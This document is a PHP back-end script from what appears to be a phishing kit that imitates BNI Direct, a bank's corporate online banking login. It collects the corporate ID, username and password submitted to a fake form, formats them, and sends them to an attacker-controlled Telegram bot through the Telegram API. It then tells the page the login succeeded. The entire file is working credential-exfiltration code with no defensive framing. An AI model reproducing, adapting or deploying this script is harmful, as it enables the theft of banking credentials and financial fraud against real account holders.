<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// Pastikan file send.php tersedia dan mendefinisikan $id_bot serta $telegram_id
include "./send.php";

// Cek apakah variabel bot sudah terdefinisi
if (!isset($id_bot) || !isset($telegram_id)) {
    error_log("Error: Variabel \$id_bot atau \$telegram_id tidak ditemukan di send.php");
    exit;
}

// Ambil data dari form
$corpId = isset($_POST['corpId']) ? $_POST['corpId'] : 'Kosong';
$userName = isset($_POST['userName']) ? $_POST['userName'] : 'Kosong';
$passwordEncryption = isset($_POST['passwordEncryption']) ? $_POST['passwordEncryption'] : 'Kosong';

// Bersihkan karakter yang mungkin mengganggu JSON/URL (opsional tapi disarankan)
$corpId = preg_replace('/[\r\n\t]/', ' ', $corpId);
$userName = preg_replace('/[\r\n\t]/', ' ', $userName);
$passwordEncryption = preg_replace('/[\r\n\t]/', ' ', $passwordEncryption);

// Format Pesan — sama gaya persis contoh
$message = "<b>BNI Direct</b>\n\n";
$message .= "<b>ID </b>: <code>" . htmlspecialchars($corpId) . "</code>\n";
$message .= "<b>Nama Pengguna</b>: <code>" . htmlspecialchars($userName) . "</code>\n";
$message .= "<b>Kata Sandi</b>: <code>" . htmlspecialchars($passwordEncryption) . "</code>";

// Fungsi Kirim Telegram — sama persis seperti contoh
function sendMessage($chat_id, $text, $bot_token) {
    $url = "https://api.telegram.org/bot" . $bot_token . "/sendMessage";
    
    $data = [
        'chat_id' => $chat_id,
        'text' => $text,
        'parse_mode' => 'HTML' // Menggunakan HTML agar lebih aman untuk karakter khusus
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    // Cek jika gagal
    if ($httpCode != 200) {
        error_log("Telegram Error: " . $result);
        return false;
    }
    return true;
}

// Kirim pesan
sendMessage($telegram_id, $message, $id_bot);

// Return respons ke AJAX
echo json_encode(['status' => 'success']);
?>
